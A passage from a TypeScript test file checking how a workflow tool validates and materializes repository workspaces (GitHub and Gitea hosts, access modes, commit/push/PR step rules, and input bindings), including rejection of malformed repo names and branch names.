    expect(parseInputValue(bool, " ")).toEqual({ ok: true, value: "" });
    const sel: ValueInputDef = { key: "s", label: "S", type: "select", required: true, options: [{ value: "a" }, { value: "b" }] };
    expect(parseInputValue(sel, "b")).toEqual({ ok: true, value: "b" });
    expect(parseInputValue(sel, "c")).toEqual({ ok: false, error: "must be one of a, b" });
    const path: ValueInputDef = { key: "p", label: "P", type: "path", required: false, default: "/repos/a" };
    expect(parseInputValue(path, "/repos/b ")).toEqual({ ok: true, value: "/repos/b" });
    expect(parseInputValue(path, "repos/b")).toEqual({ ok: false, error: "must be an absolute path" });
    expect(parseInputValue(path, "")).toEqual({ ok: true, value: "/repos/a" });
    const text: ValueInputDef = { key: "t", label: "T", type: "text", required: false };
    expect(parseInputValue(text, "  keep spacing ")).toEqual({ ok: true, value: "  keep spacing " });
  });
});

describe("github_repo workspaces", () => {
  const repoFlow = {
    name: "gh",
    inputs: [],
    workspace: { kind: "github_repo", repo: "acme/widget" },
    harness: { id: "omp", model: "anthropic/claude-sonnet-4-5" },
    steps: [
      { id: "msg", name: "Msg", kind: "prompt", prompt: "write" },
      { id: "commit", name: "Commit", kind: "git_commit", messageFrom: "msg" },
      { id: "push", name: "Push", kind: "git_push" },
      { id: "pr", name: "PR", kind: "github_pr", titleFrom: "msg", bodyFrom: "msg" },
    ],
  };
  const errorsOf = (flow: unknown): string[] => {
    const res = validateFlow(flow);
    return res.ok ? [] : res.errors;
  };
  /** `repoFlow` on Gitea, opening its PR with `kind`. */
  const onGitea = (kind: string) => ({
    ...repoFlow,
    workspace: { ...repoFlow.workspace, host: "gitea" },
    steps: repoFlow.steps.map((s) => (s.id === "pr" ? { ...s, kind } : s)),
  });
  const giteaFlow = onGitea("gitea_pr");

  test("parses with and without baseRef; host defaults to github and access to rw", () => {
    const res = validateFlow(repoFlow);
    if (!res.ok) throw new Error(res.errors.join("\n"));
    expect(res.flow.workspace).toEqual({ kind: "github_repo", host: "github", repo: "acme/widget", access: "rw" });
    expect(errorsOf({ ...repoFlow, workspace: { ...repoFlow.workspace, baseRef: "release/1.x" } })).toEqual([]);
  });

  test("host is gitea or github, kept through materializing, and cannot be bound", () => {
    const res = validateFlow(giteaFlow);
    if (!res.ok) throw new Error(res.errors.join("\n"));
    const run = materializeFlow(res.flow, {});
    expect(run.ok && run.flow.workspace).toMatchObject({ host: "gitea", repo: "acme/widget" });
    expect(errorsOf({ ...repoFlow, workspace: { ...repoFlow.workspace, host: "gitlab" } })).not.toEqual([]);
    const hostInput = { key: "h", label: "H", type: "text", required: false, default: "gitea" };
    expect(errorsOf({ ...repoFlow, inputs: [hostInput], bindings: { "workspace.host": "h" } })).not.toEqual([]);
  });

  test("rejects repos that are not two plain path segments and unsafe base branches", () => {
    for (const repo of ["../x", "a/..", "./b", "a"]) {
      expect(errorsOf({ ...repoFlow, workspace: { kind: "github_repo", repo } }).length, repo).toBeGreaterThan(0);
    }
    for (const baseRef of ["a..b", "-x", ""]) {
      expect(errorsOf({ ...repoFlow, workspace: { kind: "github_repo", repo: "acme/widget", baseRef } }).length, baseRef).toBeGreaterThan(0);
    }
  });

  test("commit/push/PR steps need access rw", () => {
    expect(errorsOf({ ...repoFlow, workspace: { ...repoFlow.workspace, access: "ro" } })).toEqual([
      'steps.1 (commit): git_commit requires workspace isolation "worktree" (or a github_repo workspace) with access "rw"',
      'steps.2 (push): git_push requires workspace isolation "worktree" (or a github_repo workspace) with access "rw"',
      'steps.3 (pr): github_pr requires workspace isolation "worktree" (or a github_repo workspace) with access "rw"',
    ]);
  });

  test("gitea_pr needs a Gitea workspace, github_pr rejects one", () => {
    const giteaOnly = 'steps.3 (pr): gitea_pr requires a github_repo workspace with host "gitea"; use github_pr for GitHub repositories';
    expect(errorsOf(giteaFlow)).toEqual([]);
    expect(errorsOf(onGitea("github_pr"))).toEqual([
      'steps.3 (pr): github_pr cannot open a pull request on a Gitea workspace (host "gitea"); use gitea_pr',
    ]);
    // `repoFlow` has no `host`, like flows stored before Gitea existed: that is GitHub.
    for (const workspace of [
      repoFlow.workspace,
      { ...repoFlow.workspace, host: "github" },
      { kind: "local_path", path: "/repo", isolation: "worktree" },
    ]) {
      expect(errorsOf({ ...giteaFlow, workspace })).toEqual([giteaOnly]);
    }
    expect(errorsOf({ ...giteaFlow, workspace: { ...giteaFlow.workspace, access: "ro" } })).toContain(
      'steps.3 (pr): gitea_pr requires workspace isolation "worktree" (or a github_repo workspace) with access "rw"',
    );
  });

  test("gitea_pr follows the PR rules: an earlier push, no loop, bindable base and draft", () => {
    expect(errorsOf({ ...giteaFlow, steps: giteaFlow.steps.filter((s) => s.id !== "push") })).toEqual([
      "steps.2 (pr): gitea_pr requires an earlier git_push step",
    ]);
    const loop = { id: "again", name: "Again", kind: "loop", to: "msg", maxIterations: 2, stop: { when: "max" } };
    expect(errorsOf({ ...giteaFlow, steps: [...giteaFlow.steps, loop] })).toEqual([
      "steps.3 (pr): gitea_pr cannot run inside a loop (it would open one pull request per iteration)",
    ]);

    const inputs = [
      { key: "base", label: "Base", type: "text", required: false },
      { key: "draft", label: "Draft", type: "boolean", required: false },
    ];
    const steps = giteaFlow.steps.map((s) => (s.id === "pr" ? { ...s, bindings: { base: "base", draft: "draft" } } : s));
    const flow = validateFlow({ ...giteaFlow, inputs, steps });
    if (!flow.ok) throw new Error(flow.errors.join("\n"));
    const run = materializeFlow(flow.flow, { base: "dev", draft: true });
    expect(run.ok && run.flow.steps[3]).toMatchObject({ kind: "gitea_pr", base: "dev", draft: true });
  });

  test("a pull request input still requires the PR checkout", () => {
    expect(
      errorsOf({ ...prFlow, workspace: { kind: "github_repo", repo: "acme/widget" } }),
    ).toContain('workspace: flows with a pull request input require workspace kind "github_checkout"');
  });

  test("workspace bindings follow the workspace kind", () => {
    const repoInput = { key: "target", label: "Target", type: "text", required: false, default: "acme/other" };
    expect(errorsOf({ ...repoFlow, inputs: [repoInput], bindings: { "workspace.repo": "target" } })).toEqual([]);
    const baseInput = { key: "base", label: "Base", type: "text", required: false, default: "a..b" };
    expect(errorsOf({ ...repoFlow, inputs: [baseInput], bindings: { "workspace.baseRef": "base" } })).toEqual([
      'bindings.workspace.baseRef: with default "a..b" of input "base": workspace.baseRef: invalid branch name',
    ]);
    expect(errorsOf({ ...repoFlow, inputs: [{ ...repoInput, type: "path", default: "/x" }], bindings: { "workspace.path": "target" } })).toEqual([
      "bindings.workspace.path: only local_path workspaces have this field",
    ]);
    const prompt = { id: "p", name: "P", kind: "prompt", prompt: "x" };
    expect(errorsOf({ ...baseFlow, inputs: [repoInput], steps: [prompt], bindings: { "workspace.repo": "target" } })).toEqual([
      "bindings.workspace.repo: only github_repo workspaces have this field",
    ]);
  });

  test("materializeFlow writes a bound repo and base branch, and revalidates them", () => {
    const flow = validateFlow({
      ...repoFlow,
      inputs: [
        { key: "target", label: "Target", type: "text", required: false },
        { key: "base", label: "Base", type: "text", required: false },
      ],
      bindings: { "workspace.repo": "target", "workspace.baseRef": "base" },
    });
    if (!flow.ok) throw new Error(flow.errors.join("\n"));
    const res = materializeFlow(flow.flow, { target: "acme/other", base: "dev" });
    if (!res.ok) throw new Error(res.errors.join("\n"));
    expect(res.flow.workspace).toEqual({ kind: "github_repo", host: "github", repo: "acme/other", baseRef: "dev", access: "rw" });
    const kept = materializeFlow(flow.flow, { target: "", base: "" });
    expect(kept.ok && kept.flow.workspace).toEqual({ kind: "github_repo", host: "github", repo: "acme/widget", access: "rw" });
    const bad = materializeFlow(flow.flow, { target: "acme/..", base: "" });
    expect(bad.ok ? [] : bad.errors).toEqual(["inputs.target: workspace.repo: invalid repository"]);
  });
});
